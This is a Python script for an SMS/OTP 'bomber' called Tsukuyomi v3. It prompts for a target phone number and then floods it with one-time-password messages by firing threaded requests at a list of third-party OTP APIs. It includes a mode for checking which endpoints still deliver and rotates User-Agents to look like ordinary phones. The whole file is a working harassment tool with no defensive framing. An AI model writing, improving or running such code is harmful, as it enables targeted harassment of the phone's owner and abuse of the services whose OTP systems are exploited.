#!/usr/bin/env python3
import json
import random
import threading
import time
import sys
import os

import requests
from colorama import Fore, Style, init

init(autoreset=True)

BANNER = f"""{Fore.RED}
  ████████╗███████╗██╗   ██╗██╗  ██╗██╗   ██╗
  ╚══██╔══╝██╔════╝██║   ██║██║ ██╔╝╚██╗ ██╔╝
     ██║   ███████╗██║   ██║█████╔╝  ╚████╔╝
     ██║   ╚════██║██║   ██║██╔═██╗   ╚██╔╝
     ██║   ███████║╚██████╔╝██║  ██╗   ██║
     ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝
{Fore.CYAN}      T S U K U Y O M I   b 0 m b e r   v 3
{Fore.YELLOW}      by kstrawboy-dev{Style.RESET_ALL}
"""

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 12; Pixel 7) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 14; ONEPLUS KB2001) AppleWebKit/537.36",
    "Mozilla/5.0 (Linux; Android 11; Redmi Note 10) AppleWebKit/537.36",
]

STATS = {"sent": 0, "failed": 0}
LOCK = threading.Lock()
requests.packages.urllib3.disable_warnings()


def load_endpoints(path="endpoints.json"):
    if not os.path.exists(path):
        print(f"{Fore.RED}[!] endpoints.json not found{Style.RESET_ALL}")
        sys.exit(1)
    with open(path) as f:
        return json.load(f)


def build_payload(obj, number):
    def sub(value):
        if isinstance(value, str):
            return value.replace("{number}", number)
        if isinstance(value, dict):
            return {k: sub(v) for k, v in value.items()}
        if isinstance(value, list):
            return [sub(v) for v in value]
        return value
    return sub(obj)


def fire(api, number, quiet=False):
    headers = {"User-Agent": random.choice(USER_AGENTS), "Accept": "*/*"}
    url = api["url"].replace("{number}", number)
    etype = api.get("type", "json")
    try:
        if etype == "form":
            payload = build_payload(api.get("data", {}), number)
            r = requests.post(url, data=payload, headers=headers, timeout=10, verify=False)
        elif etype == "query":
            r = requests.get(url, headers=headers, timeout=10, verify=False)
        else:
            headers["Content-Type"] = "application/json"
            payload = build_payload(api.get("json", {}), number)
            if api["method"].upper() == "POST":
                r = requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
            else:
                r = requests.get(url, params=payload, headers=headers, timeout=10, verify=False)

        ok = r.status_code in (200, 201, 202, 204)
        if not quiet:
            with LOCK:
                if ok:
                    STATS["sent"] += 1
                    print(f"{Fore.GREEN}[+] {api['name']:<18} -> {r.status_code}{Style.RESET_ALL}")
                else:
                    STATS["failed"] += 1
                    print(f"{Fore.YELLOW}[~] {api['name']:<18} -> {r.status_code}{Style.RESET_ALL}")
        return ok
    except requests.RequestException:
        if not quiet:
            with LOCK:
                STATS["failed"] += 1
                print(f"{Fore.RED}[-] {api['name']:<18} -> dead{Style.RESET_ALL}")
        return False


def check_mode(number):
    print(f"\n{Fore.MAGENTA}[*] CHECK MODE — testing all endpoints against {number}{Style.RESET_ALL}")
    print(f"{Fore.MAGENTA}[*] watch your phone. OTP = live endpoint. no OTP = dead.{Style.RESET_ALL}\n")
    endpoints = load_endpoints()
    live, dead = [], []
    for api in endpoints:
        ok = fire(api, number, quiet=True)
        tag = f"{Fore.GREEN}LIVE{Style.RESET_ALL}" if ok else f"{Fore.RED}DEAD{Style.RESET_ALL}"
        print(f"  [{tag}] {api['name']}")
        (live if ok else dead).append(api)
        time.sleep(0.3)
    print(f"\n{Fore.CYAN}[*] {len(live)} live / {len(dead)} dead{Style.RESET_ALL}")
    if live:
        save = input(f"{Fore.CYAN}[?] save live-only endpoints? (y/n): {Style.RESET_ALL}").strip().lower()
        if save == "y":
            with open("endpoints_live.json", "w") as f:
                json.dump(live, f, indent=2)
            print(f"{Fore.GREEN}[✓] saved {len(live)} endpoints to endpoints_live.json{Style.RESET_ALL}")
    print(f"{Fore.YELLOW}[i] now confirm on your phone which OTPs actually arrived — some APIs return 200 but die silently{Style.RESET_ALL}")


def bomb_mode(number):
    try:
        rounds = int(input(f"{Fore.CYAN}[?] cycles: {Style.RESET_ALL}").strip() or "10")
    except ValueError:
        rounds = 10
    try:
        delay = float(input(f"{Fore.CYAN}[?] delay between cycles (sec): {Style.RESET_ALL}").strip() or "0.5")
    except ValueError:
        delay = 0.5

    ep_file = "endpoints_live.json" if os.path.exists("endpoints_live.json") else "endpoints.json"
    endpoints = load_endpoints(ep_file)
    print(f"\n{Fore.MAGENTA}[*] using {ep_file} — {len(endpoints)} endpoints{Style.RESET_ALL}")
    print(f"{Fore.MAGENTA}[*] engaging {number} | {rounds} cycles | ~{rounds * len(endpoints)} requests{Style.RESET_ALL}\n")

    start = time.time()
    for cycle in range(1, rounds + 1):
        threads = [threading.Thread(target=fire, args=(api, number)) for api in endpoints]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
        print(f"{Fore.CYAN}--- cycle {cycle}/{rounds} | sent: {STATS['sent']} failed: {STATS['failed']} ---{Style.RESET_ALL}")
        if cycle < rounds:
            time.sleep(delay)

    elapsed = round(time.time() - start, 1)
    total = STATS["sent"] + STATS["failed"]
    rate = round(STATS["sent"] / total * 100, 1) if total else 0
    print(f"\n{Fore.GREEN}[✓] done in {elapsed}s — success rate {rate}%{Style.RESET_ALL}")


def main():
    print(BANNER)
    number = input(f"{Fore.CYAN}[?] target number (10 digit): {Style.RESET_ALL}").strip()
    if not (number.isdigit() and len(number) == 10):
        print(f"{Fore.RED}[!] invalid — exactly 10 digits{Style.RESET_ALL}")
        sys.exit(1)

    print(f"\n{Fore.CYAN}[1] check mode   — test all endpoints once")
    print(f"[2] bomb mode    — full attack")
    mode = input(f"[?] select: {Style.RESET_ALL}").strip()

    if mode == "1":
        check_mode(number)
    elif mode == "2":
        bomb_mode(number)
    else:
        print(f"{Fore.RED}[!] invalid choice{Style.RESET_ALL}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.RED}[!] aborted{Style.RESET_ALL}")
